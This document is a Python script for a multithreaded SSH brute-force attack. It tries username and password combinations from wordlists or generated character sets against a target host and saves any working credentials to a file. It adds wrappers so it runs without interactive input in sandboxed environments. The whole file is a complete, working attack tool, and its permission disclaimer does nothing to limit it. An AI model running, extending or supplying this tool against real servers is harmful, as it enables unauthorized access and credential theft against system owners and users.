#!/usr/bin/env python3
"""
Interactive SSH bruteforce (safe for sandboxed/non-interactive environments)

This file replaces pure `input()` usage with a safe wrapper that falls back to
command-line arguments, environment variables, or sensible defaults when stdin
is not available (which avoids `OSError: [Errno 29] I/O error` in sandboxed
runners).

IMPORTANT: Use this script only against targets you own or have explicit
permission to test.
"""

import paramiko
import socket
import time
from colorama import init, Fore
import itertools
import string
from threading import Thread
import queue
import sys
import contextlib
import os
import argparse
import json

init()

GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE

q = queue.Queue()

@contextlib.contextmanager
def suppress_stderr():
    with open(os.devnull, 'w') as devnull:
        old_stderr = sys.stderr
        sys.stderr = devnull
        try:
            yield
        finally:
            sys.stderr = old_stderr


def is_ssh_open(hostname, username, password, retry_count=3, retry_delay=10):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        with suppress_stderr():
            client.connect(hostname=hostname, username=username, password=password, timeout=3)
    except socket.timeout:
        print(f"{RED}[!] Host: {hostname} is unreachable, timed out.{RESET}")
        return False
    except paramiko.AuthenticationException:
        print(f"{RED}[-] Invalid credentials for {username}:{password}{RESET}")
        return False
    except paramiko.SSHException as e:
        if retry_count > 0:
            print(f"{BLUE}[*] SSH Exception: {str(e)}{RESET}")
            print(f"{BLUE}[*] Retrying in {retry_delay} seconds...{RESET}")
            time.sleep(retry_delay)
            return is_ssh_open(hostname, username, password, retry_count-1, retry_delay * 2)
        else:
            print(f"{RED}[!] Maximum retries reached. Skipping {username}:{password}{RESET}")
            return False
    except Exception as e:
        print(f"{RED}[!] Unexpected error: {str(e)}{RESET}")
        return False
    else:
        print(f"{GREEN}[+] Found combo:\n\tHOSTNAME: {hostname}\n\tUSERNAME: {username}\n\tPASSWORD: {password}{RESET}")
        return True


def load_lines(file_path):
    with open(file_path, 'r', encoding='utf-8', errors='ignore') as file:
        lines = [line.strip() for line in file if line.strip()]
    return lines


def generate_passwords(min_length, max_length, chars):
    for length in range(min_length, max_length + 1):
        for password in itertools.product(chars, repeat=length):
            yield ''.join(password)


def worker(host):
    while True:
        try:
            username, password = q.get(timeout=3)
        except Exception:
            # queue empty / timeout
            break
        try:
            if is_ssh_open(host, username, password):
                # append so multiple finds don't clobber
                with open("credentials.txt", "a") as f:
                    f.write(f"{username}@{host}:{password}\n")
                # clear the queue and stop workers
                with q.mutex:
                    q.queue.clear()
                break
        finally:
            q.task_done()


def prompt_yes_no(prompt, default=False, safe_default=None):
    """
    Safe prompt: tries to call input(); if that raises OSError/EOFError (sandboxed),
    returns `safe_default` or `default`.
    """
    try:
        while True:
            ans = input(f"{prompt} [{'Y/n' if default else 'y/N'}]: ").strip().lower()
            if ans == '' and default is not None:
                return default
            if ans in ('y', 'yes'):
                return True
            if ans in ('n', 'no'):
                return False
            print("Please type 'y' or 'n'.")
    except (OSError, EOFError):
        # stdin not available in this environment
        if safe_default is not None:
            print(f"(non-interactive) Using default for '{prompt}': {safe_default}")
            return safe_default
        print(f"(non-interactive) Using default for '{prompt}': {default}")
        return default


def safe_input(prompt, default=None):
    """
    A wrapper around input() that falls back to default if stdin is not available
    (avoids OSError: [Errno 29] in sandboxed runners).
    """
    try:
        val = input(prompt)
        if val is None:
            return default
        return val
    except (OSError, EOFError):
        # Non-interactive environment (unit tests or sandbox)
        if default is not None:
            print(f"(non-interactive) {prompt} -> using default: {default}")
            return default
        raise


def parse_args():
    parser = argparse.ArgumentParser(description="Interactive SSH bruteforce (safe for non-interactive envs)")
    parser.add_argument("--config", help="Path to JSON config for non-interactive runs.")
    parser.add_argument("--host", help="Target host (non-interactive)")
    parser.add_argument("--user", help="Single username (non-interactive)")
    parser.add_argument("--userlist", help="Path to userlist file (non-interactive)")
    parser.add_argument("--passlist", help="Path to passlist file (non-interactive)")
    parser.add_argument("--min-length", type=int, default=1)
    parser.add_argument("--max-length", type=int, default=4)
    parser.add_argument("--chars", default=string.ascii_lowercase + string.digits)
    parser.add_argument("--threads", type=int, default=4)
    parser.add_argument("--non-interactive-defaults", action='store_true',
                        help="If set, will use sensible defaults instead of prompting when stdin is unavailable.")
    return parser.parse_args()


def main():
    print("Interactive SSH bruteforce setup (be responsible and only target systems you own or have permission to test)")

    args = parse_args()

    cfg = {}
    if args.config:
        try:
            with open(args.config, 'r', encoding='utf-8') as cf:
                cfg = json.load(cf)
        except Exception as e:
            print(f"Failed to read config file: {e}")
            sys.exit(1)

    # Determine host: priority - CLI arg, config file, safe_input prompt (falls back to default if non-interactive)
    host = args.host or cfg.get('host')
    if not host:
        host = safe_input("Enter target hostname or IP: ", default=(cfg.get('host') if args.non_interactive_defaults else None))
    host = host.strip() if host else host
    if not host:
        print("Host is required.")
        sys.exit(1)

    # Users: userlist file preferred, then single user
    users = []
    if args.userlist or cfg.get('userlist'):
        userlist_path = args.userlist or cfg.get('userlist')
        if not os.path.isfile(userlist_path):
            print("Userlist file not found.")
            sys.exit(1)
        users = load_lines(userlist_path)
    elif args.user or cfg.get('user'):
        users = [args.user or cfg.get('user')]
    else:
        # Interactive or non-interactive default
        use_userlist = prompt_yes_no("Do you want to use a userlist file?", default=False,
                                     safe_default=(False if args.non_interactive_defaults else None))
        if use_userlist:
            userlist_path = safe_input("Path to userlist file: ", default=cfg.get('userlist'))
            if not userlist_path or not os.path.isfile(userlist_path):
                print("Userlist file not found.")
                sys.exit(1)
            users = load_lines(userlist_path)
        else:
            single_user = safe_input("Enter single username: ", default=cfg.get('user') or "root")
            if not single_user:
                print("Username required.")
                sys.exit(1)
            users = [single_user]

    # Passwords: passlist file or generation
    passwords = None
    if args.passlist or cfg.get('passlist'):
        passlist_path = args.passlist or cfg.get('passlist')
        if not os.path.isfile(passlist_path):
            print("Passlist file not found.")
            sys.exit(1)
        passwords = load_lines(passlist_path)
    else:
        use_passlist = prompt_yes_no("Do you want to use a password list file?", default=True,
                                     safe_default=(True if args.non_interactive_defaults else None))
        if use_passlist:
            passlist_path = safe_input("Path to passlist file: ", default=cfg.get('passlist'))
            if not passlist_path or not os.path.isfile(passlist_path):
                print("Passlist file not found.")
                sys.exit(1)
            passwords = load_lines(passlist_path)
        else:
            # generation params
            print("Password generation selected. Caution: combinatorial explosion possible if max length or charset is large.")
            try:
                min_len = int(safe_input("Minimum password length (default 1): ", default=str(args.min_length)))
                max_len = int(safe_input("Maximum password length (default 4): ", default=str(args.max_length)))
            except ValueError:
                print("Invalid number for lengths.")
                sys.exit(1)
            chars_input = safe_input(f"Characters to use (leave empty for lowercase+digits): ", default=args.chars)
            chars = chars_input if chars_input else args.chars
            # estimate
            estimated = sum(len(chars) ** l for l in range(min_len, max_len + 1))
            print(f"Estimated passwords to try: {estimated}")
            proceed = prompt_yes_no("Continue and generate into memory?", default=False,
                                    safe_default=(False if args.non_interactive_defaults else None))
            if not proceed:
                print("Aborting. Use a passlist file or smaller generation settings.")
                sys.exit(1)
            passwords = list(generate_passwords(min_len, max_len, chars))

    # Threads (CLI arg wins)
    threads = args.threads
    if not threads:
        try:
            threads = int(safe_input("Number of threads (default 4): ", default="4"))
        except ValueError:
            threads = 4

    print(f"[+] Usernames to try: {len(users)}")
    if isinstance(passwords, list):
        print(f"[+] Passwords to try: {len(passwords)}")
    else:
        print("[+] Generating passwords on the fly")

    # fill queue
    for user in users:
        for password in passwords:
            q.put((user, password))

    # start workers
    workers = []
    for _ in range(max(1, threads)):
        t = Thread(target=worker, args=(host,))
        t.daemon = True
        t.start()
        workers.append(t)

    # wait for queue
    q.join()

    print("Done. Check credentials.txt for any found credentials.")


# ---------- Simple tests for non-interactive environments ----------
# The following quick test runs when this file is executed directly with
# --non-interactive-defaults. It uses a tiny in-memory password list and a
# non-existent host so we don't accidentally attack anything.
# It also demonstrates the script is runnable in sandboxed environments.

if __name__ == '__main__':
    # If running in a CI/sandbox where input() is blocked, provide defaults so the
    # script doesn't raise OSError. To run tests locally interactively, omit
    # --non-interactive-defaults.
    if '--non-interactive-defaults' in sys.argv:
        # Provide a minimal config file on-the-fly and run main.
        # Create a tiny password file for demonstration (won't connect to anything):
        tmp_passfile = 'tmp_passlist.txt'
        with open(tmp_passfile, 'w') as f:
            f.write('password123\n')
            f.write('1234\n')
        # Create a tiny userlist
        tmp_userfile = 'tmp_userlist.txt'
        with open(tmp_userfile, 'w') as f:
            f.write('root\n')
        # Build config JSON
        cfg = {
            'host': '127.0.0.1',
            'userlist': tmp_userfile,
            'passlist': tmp_passfile
        }
        cfg_path = 'tmp_config.json'
        with open(cfg_path, 'w') as cf:
            json.dump(cfg, cf)
        # Reinvoke main with --config to ensure non-interactive path is exercised
        sys.argv.extend(['--config', cfg_path])

    main()
